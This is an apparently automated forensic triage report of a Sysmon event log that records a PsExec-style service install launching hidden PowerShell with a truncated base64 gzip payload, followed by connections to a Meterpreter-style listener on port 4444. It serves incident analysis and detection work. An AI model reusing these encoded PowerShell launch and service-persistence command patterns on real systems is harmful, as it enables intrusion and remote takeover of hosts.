# EVTX triage report — LM_sysmon_psexec_smb_meterpreter.evtx

- Total records parsed: **10** (unparsed: 0)
- Time range (UTC): 2019-04-30 20:26:51.793589+00:00 → 2019-04-30 20:26:54.152962+00:00
- Computers: {'IEWIN7': 10}
- Channels: {'Microsoft-Windows-Sysmon/Operational': 10}
- Event IDs: {'13': 3, '1': 3, '3': 2, '18': 1, '10': 1}

## Sysmon 1 — Process create

- 2019-04-30 20:26:52.090464+00:00 `C:\Windows\System32\cmd.exe` parent=`C:\Windows\System32\services.exe`
  cmd: `C:\Windows\system32\cmd.exe /b /c start /b /min powershell.exe -nop -w hidden -noni -c "if([IntPtr]::Size -eq 4){$b='powershell.exe'}else{$b=$env:windir+'\syswow64\WindowsPowerShell\v1.0\powershell.exe'};$s=New-Object System.Diagnostics.Pro... [2438 chars total]`
- 2019-04-30 20:26:52.106089+00:00 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` parent=`C:\Windows\System32\cmd.exe`
  cmd: `powershell.exe -nop -w hidden -noni -c "if([IntPtr]::Size -eq 4){$b='powershell.exe'}else{$b=$env:windir+'\syswow64\WindowsPowerShell\v1.0\powershell.exe'};$s=New-Object System.Diagnostics.ProcessStartInfo;$s.FileName=$b;$s.Arguments='-noni... [2390 chars total]`
- 2019-04-30 20:26:52.356089+00:00 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` parent=`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  cmd: `"powershell.exe" -noni -nop -w hidden -c &([scriptblock]::create((New-Object IO.StreamReader(New-Object IO.Compression.GzipStream((New-Object IO.MemoryStream(,[Convert]::FromBase64String('H4sIAIuvyFwCA7VW+2/aSBD+OZH6P1gVErZCMA60aSJVujVPE5xA... [2018 chars total]`

## Sysmon 10 — Process access

- 2019-04-30 20:26:52.371714+00:00 `50\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` → `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` granted_access=0x001fffff
  call_trace: `C:\Windows\SYSTEM32\ntdll.dll+4534c|C:\Windows\system32\kernel32.dll+5112b|C:\Windows\system32\kernel32.dll+2079|C:\Wind... [1607 chars total]`

## Sysmon 3 — Network connect

- 2019-04-30 20:26:53.152962+00:00 `System` → 10.0.2.19 () :33801
- 2019-04-30 20:26:54.152962+00:00 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` → 10.0.2.19 () :4444

## Sysmon 13 — Registry value set

- 2019-04-30 20:26:51.949839+00:00 `C:\Windows\system32\services.exe` set `HKLM\System\CurrentControlSet\services\hello\Start` = `DWORD (0x00000003)`
- 2019-04-30 20:26:51.981089+00:00 `C:\Windows\system32\services.exe` set `HKLM\System\CurrentControlSet\services\hello\ImagePath` = `%%COMSPEC%% /b /c start /b /min powershell.exe -nop -w hidden -noni -c "if([IntPtr]::Size -eq 4){$b='powershell.exe'}else{$b=$env:windir+'\syswow64\WindowsPowerShell\v1.0\powershell.exe'};$s=New-Objec... [2422 chars total]`
- 2019-04-30 20:26:53.199839+00:00 `C:\Windows\system32\services.exe` set `HKLM\System\CurrentControlSet\services\hello\Start` = `DWORD (0x00000004)`

## Sysmon 17/18 — Pipe created / connected

- 2019-04-30 20:26:51.793589+00:00 EID 18 pipe `\ntsvcs` image `System`

